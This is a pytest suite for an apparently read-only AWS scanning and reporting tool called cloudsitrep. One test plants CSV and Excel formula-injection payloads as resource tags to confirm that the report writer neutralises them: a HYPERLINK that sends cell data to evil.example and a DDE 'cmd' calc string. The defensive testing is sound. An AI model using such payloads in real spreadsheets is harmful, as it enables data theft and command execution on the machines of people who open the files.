import json
import time
import os
from datetime import datetime, timezone
from pathlib import Path

import boto3
import pytest
from moto import mock_aws
from openpyxl import load_workbook

from cloudsitrep.cli import iam_policy, main
from cloudsitrep.registry import COLLECTORS, load_all, select
from cloudsitrep.runner import run_scan
from cloudsitrep.session import AwsContext

REGION = "us-east-1"
# Owner-only file modes (umask 077, chmod 600) exist on Linux (POSIX); on Windows the output
# folder's ACL (the user profile) decides, and st_mode only reflects the read-only flag.
POSIX_MODES = os.name != "nt"
MW_TASK_PARAMS: dict = {}     # window ID -> TaskInvocationParameters (moto doesn't return them)
# Answers for calls moto doesn't implement (empty by default). Tests put data in with
# monkeypatch.setitem(AWS_FAKES, "Operation", response-or-callable(params)).
AWS_FAKES: dict = {}
MOTO_GAPS = {
    "ListCommandInvocations": {"CommandInvocations": []},
    "DescribePendingMaintenanceActions": {"PendingMaintenanceActions": []},
    "DescribeUpdateActions": {"UpdateActions": []},
    "DescribeVirtualInterfaces": {"virtualInterfaces": []},
    "DescribeConnections": {"connections": []},
    "DescribeDBMajorEngineVersions": {"DBMajorEngineVersions": []},
    "DescribeClusterVersions": {"clusterVersions": []},
    "ListServiceQuotas": {"Quotas": []},
    "DescribeReservedInstances": {"ReservedInstances": []},
    "DescribeReservedDBInstances": {"ReservedDBInstances": []},
    "DescribeSavingsPlans": {"savingsPlans": []},
    "ListResourceComplianceSummaries": {"ResourceComplianceSummaryItems": []},
    "ListImagePipelines": {"imagePipelineList": []},                                    # moto has no imagebuilder
    "ListImagePipelineImages": {"imageSummaryList": []},
    "ListServers": {"Servers": []},                                                      # Transfer Family, not in moto
    "DescribeBrokerEngineTypes": {"BrokerEngineTypes": []}, "ListKafkaVersions": {"KafkaVersions": []},   # not in moto
    "GetAutoTerminationPolicy": {},
    "GetEnabledStandards": {"StandardsSubscriptions": []}, "ListAnalyzers": {"analyzers": []},   # not in moto (nor the Macie calls below)
    "GetFindingStatistics": {"countsByGroup": []}, "ListClassificationJobs": {"items": []},
    "ListResourcesForWebACL": {"ResourceArns": []}, "ListFirewalls": {"Firewalls": []},
    "ListDistributionsByWebACLId": {"DistributionList": {"Items": [], "Quantity": 0}},
    "DescribeClientVpnEndpoints": {"ClientVpnEndpoints": []},                          # not in moto (nor Global Accelerator)
    "ListAccelerators": {"Accelerators": []}, "ListCustomRoutingAccelerators": {"Accelerators": []},
    "DescribeFleets": {"Fleets": []}, "DescribeImageBuilders": {"ImageBuilders": []},   # ... and no appstream (its DescribeImages shares a name with EC2's: tests fake it)
}


def _main_workbook(extracted):
    """The one main workbook of an unzipped report (the Scan Errors workbook has a similar name)."""
    found = list((extracted / "Report").glob("*Situation Report*.xlsx"))
    assert len(found) == 1, found
    return found[0]


@pytest.fixture
def menu_env(tmp_path, monkeypatch):
    """Menu tests: no AWS profiles or credentials, no saved answers, settings kept in a temporary output root."""
    for v in ("CLOUDSITREP_FIPS", "CLOUDSITREP_ORGANIZATION", "CLOUDSITREP_MARKING", "CLOUDSITREP_OUTPUT",
              "CLOUDSITREP_BOUNDARY", "AWS_PROFILE", "AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY",
              "AWS_SESSION_TOKEN"):
        monkeypatch.delenv(v, raising=False)
    monkeypatch.setenv("AWS_CONFIG_FILE", str(tmp_path / "no-config"))
    monkeypatch.setenv("AWS_SHARED_CREDENTIALS_FILE", str(tmp_path / "no-credentials"))
    monkeypatch.setenv("CLOUDSITREP_OUTPUT_ROOT", str(tmp_path / "root"))
    monkeypatch.setenv("AWS_EC2_METADATA_DISABLED", "true")     # no credentials: fail at once, not after IMDS retries
    return tmp_path / "root"


@pytest.fixture(autouse=True)
def ssm_gap_in_moto(monkeypatch):
    """moto does not implement ssm:DescribeInstanceInformation; while moto is active, answer it
    with 'no managed instances' so a simulated account scans Complete. (Stubber-based tests are
    unaffected: they run with moto inactive.) Error handling is tested separately."""
    from botocore.client import BaseClient
    from moto.core.models import botocore_stubber
    real = BaseClient._make_api_call

    def call(self, operation, params):
        if operation in AWS_FAKES and botocore_stubber.enabled:
            fake = AWS_FAKES[operation]
            return fake(params) if callable(fake) else fake
        if operation in MOTO_GAPS and botocore_stubber.enabled:
            return MOTO_GAPS[operation]
        if operation == "DescribeInstanceInformation" and botocore_stubber.enabled:
            return {"InstanceInformationList": []}
        if operation == "ListProtectedResources" and botocore_stubber.enabled:   # also not in moto
            return {"Results": []}
        if operation == "ListAssociations" and botocore_stubber.enabled:         # not in moto
            return {"Associations": []}
        if operation == "DescribePatchGroups" and botocore_stubber.enabled:      # not in moto
            return {"Mappings": []}
        if operation == "GetMaintenanceWindowTask" and botocore_stubber.enabled:  # not in moto: echo the task
            tasks = real(self, "DescribeMaintenanceWindowTasks", {"WindowId": params["WindowId"]})["Tasks"]
            task = next(t for t in tasks if t["WindowTaskId"] == params["WindowTaskId"])
            return {"WindowId": params["WindowId"], "WindowTaskId": params["WindowTaskId"],
                    "TaskInvocationParameters": MW_TASK_PARAMS.get(params["WindowId"], {}),
                    "Targets": task.get("Targets", [])}
        return real(self, operation, params)
    monkeypatch.setattr(BaseClient, "_make_api_call", call)


@pytest.fixture(autouse=True)
def fake_creds(monkeypatch):
    for k, v in {"AWS_ACCESS_KEY_ID": "testing", "AWS_SECRET_ACCESS_KEY": "testing",
                 "AWS_SESSION_TOKEN": "testing", "AWS_DEFAULT_REGION": REGION}.items():
        monkeypatch.setenv(k, v)
    monkeypatch.delenv("AWS_PROFILE", raising=False)
    # moto answers inside botocore, not on the network: no reachability probe unless a test asks
    monkeypatch.setenv("CLOUDSITREP_PROBE", "off")


def seed():
    ec2 = boto3.client("ec2", region_name=REGION)
    vpc = ec2.create_vpc(CidrBlock="10.10.0.0/16")["Vpc"]["VpcId"]
    sg = ec2.create_security_group(GroupName="web", Description="web", VpcId=vpc)["GroupId"]
    ec2.authorize_security_group_ingress(GroupId=sg, IpPermissions=[
        {"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22, "IpRanges": [{"CidrIp": "0.0.0.0/0"}]}])
    ami = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    ec2.run_instances(ImageId=ami, MinCount=1, MaxCount=1, InstanceType="t3.micro",
                      TagSpecifications=[{"ResourceType": "instance", "Tags": [{"Key": "Name", "Value": "web1"}]}])
    boto3.client("s3", region_name=REGION).create_bucket(Bucket="cc-test-bucket")
    iam = boto3.client("iam")
    iam.create_user(UserName="alice")
    iam.create_access_key(UserName="alice")
    iam.create_policy(PolicyName="too-broad", PolicyDocument=json.dumps(
        {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}))
    iam.create_role(RoleName="app", AssumeRolePolicyDocument=json.dumps(
        {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Principal": {"Service": "ec2.amazonaws.com"},
                                                 "Action": "sts:AssumeRole"}]}))
    boto3.client("rds", region_name=REGION).create_db_instance(
        DBInstanceIdentifier="db1", DBInstanceClass="db.t3.micro", Engine="postgres",
        MasterUsername="u", MasterUserPassword="password123", AllocatedStorage=20)


@mock_aws
def test_full_scan_and_outputs(tmp_path):
    seed()
    aws = AwsContext()
    assert aws.partition == "aws" and not aws.fips
    res = run_scan(aws, select(["all"]), [REGION], workers=4, quiet=True)

    assert {r["Name"] for r in res.rows["ec2_instances"]} == {"web1"}
    open_rules = [r for r in res.rows["security_group_rules"] if r["OpenToWorld"]]
    assert any(r["Ports"] == "22" for r in open_rules)
    assert [b["Bucket"] for b in res.rows["s3_buckets"]] == ["cc-test-bucket"]
    alice = next(u for u in res.rows["iam_users"] if u["UserName"] == "alice")
    assert alice["ActiveAccessKeys"] == 1
    assert any(p["PolicyName"] == "too-broad" and p["GrantsFullAdmin"] for p in res.rows["iam_policies"])
    assert any(r["RoleName"] == "app" and "ec2.amazonaws.com" in r["TrustedPrincipals"]
               for r in res.rows["iam_roles"])
    assert res.rows["rds_instances"][0]["DBInstanceIdentifier"] == "db1"
    assert all(r["Account"] == aws.account for rows in res.rows.values() for r in rows)

    real_errors = [e for e in res.errors if e["Severity"] == "error"]
    print("errors:", real_errors)

    from cloudsitrep.output import write_all
    paths = write_all(res, tmp_path, ["xlsx", "csv", "json"], "TEST")
    wb = load_workbook(paths[0])
    assert "Summary" in wb.sheetnames and "EC2 Instances" in wb.sheetnames
    assert wb["EC2 Instances"].max_row == 3   # navigation bar, header, one instance
    assert (paths[1] / "EC2 Instances.csv").exists()
    assert json.loads(paths[2].read_text())["account"] == aws.account


@mock_aws
def test_cli_scan_subset(tmp_path, capsys, monkeypatch):
    import zipfile
    seed()
    result_file = tmp_path / "result.txt"
    monkeypatch.setenv("CLOUDSITREP_RESULT_FILE", str(result_file))
    rc = main(["scan", "-r", REGION, "-s", "core,patching,iam_users", "-n", "Example",
               "-o", str(tmp_path / "out"), "-q"])
    assert rc == 0
    out = capsys.readouterr().out.strip().splitlines()
    assert len(out) == 1 and out[0].endswith("Example - AWS Situation Report - " + out[0].split(" - ")[-1])
    zpath = Path(out[0])
    assert zpath.suffix == ".zip" and result_file.read_text() == str(zpath)
    # only the zip (plus the history and the run log) is left behind - no staging or resume folder
    assert sorted(p.name for p in (tmp_path / "out").iterdir()) == [".cloudsitrep-data", ".cloudsitrep-history",
                                                                   zpath.name, "last-run.log"]
    names = zipfile.ZipFile(zpath).namelist()
    tops = {n.split("/")[0] for n in names}
    # one report, scan data and its guide, and Scan Errors listing what is not enabled (Inspector, for Open Ports)
    assert tops == {"Report", "Data", "Combine All Reports", "Scan Errors"}
    xlsx = [n for n in names if n.endswith(".xlsx") and n.startswith("Report/")]
    assert len(xlsx) == 1 and not any("NIST" in n or "Integrated" in n for n in names)
    with zipfile.ZipFile(zpath) as z:
        z.extract(xlsx[0], tmp_path / "x")
    wb = load_workbook(tmp_path / "x" / xlsx[0])
    assert wb.sheetnames[:5] == ["Briefing", "Summary", "Fix First", "Operations Checks", "Fix Commands"]
    assert {"IAM Users", "Security Group Rules", "Patch Compliance", "Patch Details"} <= set(wb.sheetnames)
    # tabs grouped by section: patching sheets together, then compute, network, ..., identity
    names = wb.sheetnames
    assert names.index("Patch Compliance") < names.index("EC2 Instances") < names.index("Security Group Rules") \
        < names.index("IAM Users")
    colours = {n: wb[n].sheet_properties.tabColor.rgb[-6:] for n in names}
    assert colours["Patch Dashboard"] == colours["Patch Details"] != colours["EC2 Instances"]
    # the zip is named for the day the scan started (UTC); the report inside keeps the month
    import datetime as _dt
    day = _dt.datetime.now(_dt.timezone.utc)
    assert zpath.name in (f"Example - AWS Situation Report - {d.day} {d:%b %Y}.zip"
                          for d in (day, day - _dt.timedelta(days=1)))   # a run that crossed midnight UTC
    import re as _re
    assert _re.search(r"/Example - AWS Situation Report - [A-Z][a-z]{2} \d{4}\.xlsx$", xlsx[0])   # month, no day
    # a second run the same day never overwrites the first
    main(["scan", "-r", REGION, "-s", "vpcs", "-n", "Example", "-o", str(tmp_path / "out"), "-q"])
    second = Path(capsys.readouterr().out.strip())
    assert second.name.endswith(" (2).zip") and zpath.exists()


@mock_aws
def test_cli_no_zip_keeps_separate_files(tmp_path, capsys):
    rc = main(["scan", "-r", REGION, "-s", "vpcs", "-n", "Example", "-o", str(tmp_path), "-q", "--no-zip"])
    assert rc == 0
    outs = capsys.readouterr().out.strip().splitlines()
    assert outs[0].endswith(".xlsx") and os.path.exists(outs[0])
    assert not any("Integrated Inventory Workbook" in o for o in outs)   # IIW is opt-in since 0.4


def test_bad_args():
    assert main(["scan", "-s", "nope", "-q"]) == 2
    assert main(["scan", "-f", "pdf", "-q"]) == 2


def test_registry_and_policy():
    load_all()
    assert len(COLLECTORS) >= 20
    assert all(c.actions for c in COLLECTORS.values())
    pol = iam_policy(["all"])
    acts = pol["Statement"][0]["Action"]
    assert "ec2:DescribeInstances" in acts and not any(a.split(":")[1].startswith(("Put", "Delete", "Create"))
                                                       for a in acts)
    # never a way to read secret values or API keys
    every = [a for st in pol["Statement"] for a in st["Action"]]
    assert not any(a in every for a in ("secretsmanager:GetSecretValue", "ssm:GetParameter", "kms:Decrypt"))
    api = next(st for st in pol["Statement"] if "apigateway:GET" in st["Action"])
    assert api["Resource"] != "*" and all(r.endswith(("/restapis", "/apis")) for r in api["Resource"])


@mock_aws
def test_govcloud_partition_and_fips(monkeypatch):
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-gov-west-1")
    aws = AwsContext()
    # moto reports the partition from the region; FIPS should switch on automatically.
    assert aws.partition == "aws-us-gov"
    assert aws.fips is True
    assert aws.home_region == "us-gov-west-1"
    assert aws.client("ec2", "us-gov-west-1").meta.config.use_fips_endpoint is True
    # Every service uses FIPS in GovCloud - no exception list
    for svc in ("route53", "iam", "opensearch", "securityhub", "kms", "lambda"):
        assert aws.client(svc, "us-gov-west-1").meta.config.use_fips_endpoint is True, svc
    # Capture the real request host: S3 should go to the s3-fips endpoint.
    s3 = aws.client("s3", "us-gov-west-1")
    hosts = []
    s3.meta.events.register("before-send", lambda request, **_: hosts.append(request.url))
    s3.list_buckets()
    assert "s3-fips.us-gov-west-1" in hosts[0]
    assert set(aws.enabled_regions()) <= {"us-gov-west-1", "us-gov-east-1"}


@pytest.mark.parametrize("text,ver,expected", [
    ("Microsoft Windows Server 2016 Datacenter", "10.0.14393", "Windows Server 2016"),
    ("Microsoft Windows Server 2022 Datacenter", "10.0.20348", "Windows Server 2022"),
    ("Windows_Server-2012-R2_RTM-English-64Bit-Base-2023.01.11", "", "Windows Server 2012 R2"),
    ("Microsoft Windows", "10.0.17763", "Windows Server 2019"),
    ("Red Hat Enterprise Linux Server", "7.9", "RHEL 7"),
    ("Red Hat Enterprise Linux", "8.6", "RHEL 8"),
    ("RHEL-6.10_HVM-20190128-x86_64-0-Hourly2-GP2", "", "RHEL 6"),
    ("RHEL-9.4.0_HVM-20240605-x86_64-82-Hourly2-GP3", "", "RHEL 9"),
    ("Amazon Linux", "2", "Amazon Linux 2"),
    ("al2023-ami-2023.5.20240624.0-kernel-6.1-x86_64", "", "Amazon Linux 2023"),
    ("ubuntu/images/hvm-ssd/ubuntu-focal-20.04-amd64-server-20240531", "", "Ubuntu 20.04"),
    ("golden-image-app-v3", "", ""),
])
def test_os_normalize(text, ver, expected):
    from cloudsitrep.osinfo import normalize
    assert normalize(text, ver)[0] == expected


@mock_aws
def test_ec2_os_detection_from_ami(tmp_path):
    ec2 = boto3.client("ec2", region_name=REGION)
    src = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    inst = ec2.run_instances(ImageId=src, MinCount=1, MaxCount=1)["Instances"][0]["InstanceId"]
    rhel = ec2.create_image(InstanceId=inst, Name="RHEL-7.9_HVM-20230809-x86_64-0-Hourly2-GP2")["ImageId"]
    win = ec2.create_image(InstanceId=inst, Name="Windows_Server-2016-English-Full-Base-2024.01.10")["ImageId"]
    ec2.run_instances(ImageId=rhel, MinCount=2, MaxCount=2)
    ec2.run_instances(ImageId=win, MinCount=1, MaxCount=1)
    res = run_scan(AwsContext(), select(["ec2_instances"]), [REGION], quiet=True)
    by_ami = {r["ImageId"]: r for r in res.rows["ec2_instances"]}
    assert by_ami[rhel]["OS"] == "RHEL 7" and by_ami[rhel]["OSVersion"] == "7.9"
    assert by_ami[rhel]["OSSupport"].startswith("End of maintenance")
    assert by_ami[win]["OS"] == "Windows Server 2016"
    assert by_ami[rhel]["OSSource"].startswith("AMI name")

    from cloudsitrep.output import os_summary, write_all
    summ = {s["OS"]: s for s in os_summary(res)}
    assert summ["RHEL 7"]["Total"] == 2 and summ["Windows Server 2016"]["Running"] >= 1
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"])[0])
    assert "OS Summary" in wb.sheetnames


def test_ssm_beats_ami():
    from cloudsitrep.osinfo import classify
    row = classify({"PlatformDetails": "Windows"},
                   {"PlatformName": "Microsoft Windows Server 2022 Datacenter", "PlatformVersion": "10.0.20348",
                    "PingStatus": "Online"},
                   {"Name": "Windows_Server-2016-English-Full-Base-2020.01.01"})
    assert row["OS"] == "Windows Server 2022" and row["OSSource"] == "SSM agent" and row["SSMAgent"] == "Online"


@mock_aws
def test_report_title(tmp_path):
    from cloudsitrep.output import write_xlsx
    res = run_scan(AwsContext(), select(["vpcs"]), [REGION], quiet=True)
    month = res.started.strftime("%b %Y")
    wb = load_workbook(write_xlsx(res, tmp_path / "a.xlsx", "TestSystem"))
    assert wb["Summary"]["A1"].value == f"TestSystem - AWS Situation Report - {month}"
    wb = load_workbook(write_xlsx(res, tmp_path / "b.xlsx", ""))
    assert wb["Summary"]["A1"].value == f"AWS Situation Report - {month}"


@mock_aws
def test_file_names_and_properties(tmp_path):
    import zipfile
    from cloudsitrep.output import write_all
    res = run_scan(AwsContext(), select(["vpcs"]), [REGION], quiet=True)
    month = res.started.strftime("%b %Y")
    p1 = write_all(res, tmp_path, ["xlsx", "csv"], "example_system")
    assert p1[0].name == f"example_system - AWS Situation Report - {month}.xlsx"
    assert (p1[1] / "VPCs.csv").exists()
    p2 = write_all(res, tmp_path, ["xlsx"], "example_system")
    assert p2[0].name.endswith(f"{month} (2).xlsx")
    with zipfile.ZipFile(p1[0]) as z:
        blob = (z.read("docProps/core.xml") + z.read("docProps/app.xml")).decode().lower()
    assert "openpyxl" not in blob and "microsoft excel" not in blob and "cloudsitrep" not in blob
    custom = {p.name: p.value for p in load_workbook(p1[0]).custom_doc_props.props}
    assert custom["Scan status"] == "Complete" and not {"CloudSitrep version", "Build manifest SHA-256"} & set(custom)
    wb = load_workbook(p1[0])
    assert wb.properties.creator == wb.properties.lastModifiedBy == res.arn.split("/")[-1]


@mock_aws
def test_errors_go_to_separate_workbook(tmp_path):
    from cloudsitrep.output import write_all
    res = run_scan(AwsContext(), select(["vpcs", "ec2_instances"]), [REGION], quiet=True)
    res.errors.append({"Collector": "vpcs", "Region": REGION, "Severity": "error",
                       "Code": "AccessDenied", "Message": "not authorized to perform ec2:DescribeVpcs"})
    paths = write_all(res, tmp_path, ["xlsx", "csv", "json"], "TestSystem")
    report = next(p for p in paths if p.name.endswith("Situation Report - " + p.name.split(" - ")[-1]) and p.suffix == ".xlsx")
    csvdir = next(p for p in paths if p.is_dir() and "CSV" in p.name)
    js = next(p for p in paths if p.suffix == ".json")
    errs = next(p for p in paths if p.name.endswith(" - Scan Errors.xlsx"))
    assert errs.name.endswith(" - Scan Errors.xlsx")
    wb = load_workbook(report)
    assert "Errors" not in wb.sheetnames
    cells = [str(c.value) for row in wb["Summary"].iter_rows() for c in row if c.value is not None]
    # no error list in the inventory - only the one-line scan status pointing to the separate workbook
    assert "Partial - some data could not be read (see the Scan Errors workbook)" in cells
    assert any(v.endswith("All are listed in the separate Scan Errors workbook, written next to this report.") for v in cells)
    assert "AccessDenied" not in " ".join(cells)
    assert not any("rror" in f.name for f in csvdir.iterdir())
    assert "errors" not in json.loads(js.read_text())
    ews = load_workbook(errs)["Scan Errors"]
    vals = [c.value for row in ews.iter_rows() for c in row]
    assert "AccessDenied" in vals and "VPCs" in vals
    # No errors -> no errors workbook
    res.errors.clear()
    assert not any("Scan Errors" in p.name for p in write_all(res, tmp_path / "clean", ["xlsx"], "TestSystem"))


@mock_aws
def test_region_shortcuts():
    from cloudsitrep.cli import resolve_regions
    aws = AwsContext()
    us = resolve_regions(aws, ["us"])
    assert us and all(r.startswith("us-") for r in us) and "us-east-1" in us and "us-west-2" in us
    assert not any(r.startswith(("eu-", "ap-", "ca-", "sa-")) for r in us)
    assert resolve_regions(aws, ["us", "eu-west-1"])[-1] == "eu-west-1"
    assert len(resolve_regions(aws, ["all"])) > len(us)
    assert resolve_regions(aws, ["us-east-1", "US-EAST-1"]) == ["us-east-1"]
    with pytest.raises(ValueError):
        resolve_regions(aws, ["us-gov-west-1"])  # wrong partition for commercial creds


@mock_aws
def test_region_shortcut_govcloud(monkeypatch):
    from cloudsitrep.cli import resolve_regions
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-gov-west-1")
    assert set(resolve_regions(AwsContext(), ["us"])) == {"us-gov-west-1", "us-gov-east-1"}


@mock_aws
def test_menu_us_regions(tmp_path, monkeypatch, capsys, menu_env):
    # 4 = custom; groups=1 (core), no per-type pick, regions choice 1 (US), format 1 (xlsx), folder, name,
    # FIPS=n, classification (commercial: 1 = FOR INTERNAL USE ONLY), start? (Enter = yes)
    answers = iter(["4", "1", "n", "1", "1", str(tmp_path), "TestSystem", "n", "1", "", ""])
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    import cloudsitrep.cli as cli
    seen = {}
    real = cli.run_scan
    monkeypatch.setattr(cli, "run_scan", lambda aws, cols, regions, **kw: seen.setdefault("r", regions) and real(
        aws, cols[:1], regions[:1], **kw))
    assert main([]) == 0
    assert seen["r"] and all(r.startswith("us-") for r in seen["r"])
    zpath = next(tmp_path.glob("*.zip"))
    import zipfile
    with zipfile.ZipFile(zpath) as z:
        z.extractall(tmp_path / "x")
    wb = load_workbook(_main_workbook(tmp_path / "x"))
    assert wb["Summary"]["A1"].value == "FOR INTERNAL USE ONLY"
    assert wb["Summary"].oddFooter.center.text == "FOR INTERNAL USE ONLY"


@mock_aws
def test_formula_injection_neutralised(tmp_path):
    """A tag like =HYPERLINK(...) must never become a live formula in the xlsx or CSV."""
    import zipfile
    from cloudsitrep.output import write_all
    evil = '=HYPERLINK("http://evil.example/?d="&A1,"Click me")'
    ec2 = boto3.client("ec2", region_name=REGION)
    for val in (evil, "+cmd|' /C calc'!A0", "@SUM(1+1)", "-2+3"):
        ec2.create_vpc(CidrBlock="10.9.0.0/16",
                       TagSpecifications=[{"ResourceType": "vpc", "Tags": [{"Key": "Name", "Value": val}]}])
    res = run_scan(AwsContext(), select(["vpcs"]), [REGION], quiet=True)
    xlsx, csvdir, *_ = write_all(res, tmp_path, ["xlsx", "csv"], "=EVIL()")
    with zipfile.ZipFile(xlsx) as z:
        for name in z.namelist():
            if name.startswith("xl/worksheets/"):
                assert "<f>" not in z.read(name).decode(), name
    names = [c.value for row in load_workbook(xlsx)["VPCs"].iter_rows() for c in row]
    assert evil in names  # still shown, as plain text
    text = (csvdir / "VPCs.csv").read_text()
    assert "'=HYPERLINK" in text and "'+cmd" in text and "'@SUM" in text and "'-2+3" in text


def test_fips_endpoint_hosts_govcloud(monkeypatch):
    """Resolve real request hosts (no network): GovCloud must use FIPS hosts where they exist."""
    import botocore.session
    from botocore.config import Config
    monkeypatch.setenv("AWS_ACCESS_KEY_ID", "t")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "t")
    sess = botocore.session.get_session()
    expect = {"opensearch": "es-fips.us-gov-west-1", "securityhub": "securityhub-fips.us-gov-west-1",
              "kms": "kms-fips.us-gov-west-1", "lambda": "lambda-fips.us-gov-west-1",
              "s3": "s3-fips.us-gov-west-1"}
    ops = {"opensearch": "list_domain_names", "securityhub": "describe_hub", "kms": "list_keys",
           "lambda": "list_functions", "s3": "list_buckets"}

    class Stop(Exception):
        pass

    for svc, host in expect.items():
        c = sess.create_client(svc, region_name="us-gov-west-1", config=Config(use_fips_endpoint=True))
        seen = []

        def hook(request, **_):
            seen.append(request.url)
            raise Stop

        c.meta.events.register("before-send", hook)
        with pytest.raises(Stop):
            getattr(c, ops[svc])()
        assert host in seen[0], (svc, seen)


@mock_aws
def test_endpoints_are_recorded():
    aws = AwsContext()
    run_scan(aws, select(["vpcs"]), [REGION], quiet=True)
    assert any("ec2" in h for h in aws.endpoints) and any("sts" in h for h in aws.endpoints)






@mock_aws
def test_audit_log(tmp_path):
    from cloudsitrep.audit import append_audit_record
    from cloudsitrep.output import write_all
    aws = AwsContext()
    res = run_scan(aws, select(["vpcs"]), [REGION], quiet=True)
    outs = write_all(res, tmp_path / "out", ["xlsx", "json"], "TestSystem")
    log = tmp_path / "audit.log"
    append_audit_record(log, aws, res, outs, "TestSystem")
    append_audit_record(log, aws, res, outs, "TestSystem")
    lines = [json.loads(x) for x in log.read_text().splitlines()]
    assert len(lines) == 2
    assert POSIX_MODES is False or oct(log.stat().st_mode)[-3:] == "600"
    rec = lines[0]
    assert rec["target"]["account"] == aws.account and rec["operator"]["caller_arn"] == aws.arn
    # xlsx + json, plus the fix-command and ticket files when there are findings (moto's VPC has no flow logs)
    assert rec["crypto"]["endpoints_contacted"] and len(rec["outputs"]) >= len(outs) >= 2   # folders: every file
    assert all(len(o["sha256"]) == 64 for o in rec["outputs"])






def _stubbed_ctx(responses):
    """A collector context whose clients replay canned AWS responses (SSM APIs aren't in moto)."""
    import datetime as dt
    import botocore.session
    from botocore.stub import Stubber
    sess = botocore.session.get_session()
    clients = {}
    stubbers = _stubbed_ctx.stubbers = []
    for svc, calls in responses.items():
        c = sess.create_client(svc, region_name=REGION, aws_access_key_id="t", aws_secret_access_key="t")
        st = Stubber(c)
        for call in calls:
            op, resp = call[0], call[1]
            expected = call[2] if len(call) > 2 else None
            st.add_response(op, resp, expected) if expected is not None else st.add_response(op, resp)
        st.activate()
        stubbers.append(st)
        clients[svc] = c

    from cloudsitrep.session import RegionContext

    class Ctx:
        region = REGION
        account = "123456789012"
        partition = "aws"
        note = RegionContext.note
        try_call = RegionContext.try_call

        def __init__(self):
            self.problems = []

        def client(self, service, region=None):
            return clients[service]
    return Ctx()


EC2_NAMES = ("describe_instances", {"Reservations": [{"Instances": [
    {"InstanceId": "i-aaa", "Tags": [{"Key": "Name", "Value": "web1"}]},
    {"InstanceId": "i-bbb", "Tags": [{"Key": "Name", "Value": "db1"}]},
    {"InstanceId": "i-ccc", "Tags": [{"Key": "Name", "Value": "app1"}]}]}]})


def _software_and_patch_rows():
    import datetime as dt
    from cloudsitrep.collectors.software import patch_compliance, software_inventory
    app = lambda n, v, p="Red Hat, Inc.": {"Name": n, "Version": v, "Publisher": p, "Architecture": "x86_64"}
    entries = lambda iid, items, token=None: {
        "TypeName": "AWS:Application", "InstanceId": iid, "SchemaVersion": "1.1",
        "CaptureTime": "2026-12-10T00:00:00Z", "Entries": items, **({"NextToken": token} if token else {})}
    req = lambda iid, token=None: {"InstanceId": iid, "TypeName": "AWS:Application", "MaxResults": 50,
                                   **({"NextToken": token} if token else {})}
    sw_ctx = _stubbed_ctx({
        "ssm": [("describe_instance_information", {"InstanceInformationList": [
                    {"InstanceId": "i-aaa"}, {"InstanceId": "i-bbb"}, {"InstanceId": "i-ccc"}]}, None),
                # i-aaa spans two pages: the second must be requested with the NextToken
                ("list_inventory_entries", entries("i-aaa", [app("openssl", "3.0.7")], "page2"), req("i-aaa")),
                ("list_inventory_entries", entries("i-aaa", [app("nginx", "1.24.0")]), req("i-aaa", "page2")),
                ("list_inventory_entries", entries("i-bbb", [app("openssl", "3.0.7"), app("=HYPERLINK(1)", "1")]),
                 req("i-bbb")),
                ("list_inventory_entries", entries("i-ccc", []), req("i-ccc"))],
        "ec2": [EC2_NAMES]})
    now = dt.datetime.now(dt.timezone.utc)
    pc_ctx = _stubbed_ctx({
        "ssm": [("describe_instance_information", {"InstanceInformationList": [
                    {"InstanceId": "i-aaa"}, {"InstanceId": "i-bbb"}, {"InstanceId": "i-ccc"}]}),
                ("describe_instance_patch_states", {"InstancePatchStates": [
                    {"InstanceId": "i-aaa", "PatchGroup": "default", "BaselineId": "pb-0123456789abcdef0", "OperationStartTime": now,
                     "OperationEndTime": now, "Operation": "Scan", "MissingCount": 0, "FailedCount": 0,
                     "InstalledCount": 120},
                    {"InstanceId": "i-bbb", "PatchGroup": "default", "BaselineId": "pb-0123456789abcdef0", "OperationStartTime": now,
                     "OperationEndTime": now, "Operation": "Install", "MissingCount": 5, "FailedCount": 1,
                     "CriticalNonCompliantCount": 2, "SecurityNonCompliantCount": 1, "InstalledCount": 80}]})],
        "ec2": [EC2_NAMES]})
    tag = lambda rows: [{"Account": "123456789012", "Region": REGION, **r} for r in rows]
    sw = tag(software_inventory(sw_ctx))
    pc = tag(patch_compliance(pc_ctx))
    return sw, pc


def test_software_and_patch_collectors():
    sw, pc = _software_and_patch_rows()
    assert len(sw) == 4 and {r["InstanceName"] for r in sw} == {"web1", "db1"}
    assert {r["Software"] for r in sw if r["InstanceId"] == "i-aaa"} == {"openssl", "nginx"}  # both pages
    assert {(r["Software"], r["Version"]) for r in sw} >= {("openssl", "3.0.7"), ("nginx", "1.24.0")}
    by = {r["InstanceId"]: r for r in pc}
    assert by["i-aaa"]["PatchStatus"] == "Compliant"
    assert by["i-bbb"]["PatchStatus"] == "Non-compliant" and by["i-bbb"]["MissingCount"] == 5
    assert by["i-ccc"]["PatchStatus"] == "Never scanned"
    assert by["i-bbb"]["CriticalMissing"] == 2 and by["i-bbb"]["SecurityMissing"] == 1


def test_software_and_patch_outputs(tmp_path):
    import datetime as dt
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.output import write_all
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    sw, pc = _software_and_patch_rows()
    ec2 = [{"Account": "123456789012", "Region": REGION, "InstanceId": i, "Name": n, "State": "running",
            "OS": "RHEL 8", "OSVersion": "8.6", "InstanceType": "t3.micro", "IMDSv2Required": True}
           for i, n in (("i-aaa", "web1"), ("i-bbb", "db1"), ("i-ccc", "app1"), ("i-ddd", "nossm"))]
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION],
                     started=dt.datetime.now(dt.timezone.utc), finished=dt.datetime.now(dt.timezone.utc),
                     rows={"ec2_instances": ec2, "software_inventory": sw, "patch_compliance": pc},
                     collectors=sel(["ec2_instances", "software_inventory", "patch_compliance"]))
    inv_x, inv_csv, *_ = write_all(res, tmp_path, ["xlsx", "csv"], "TestSystem")

    inv = load_workbook(inv_x)
    assert inv.sheetnames[:5] == ["Briefing", "Summary", "Fix First", "Operations Checks", "Fix Commands"]
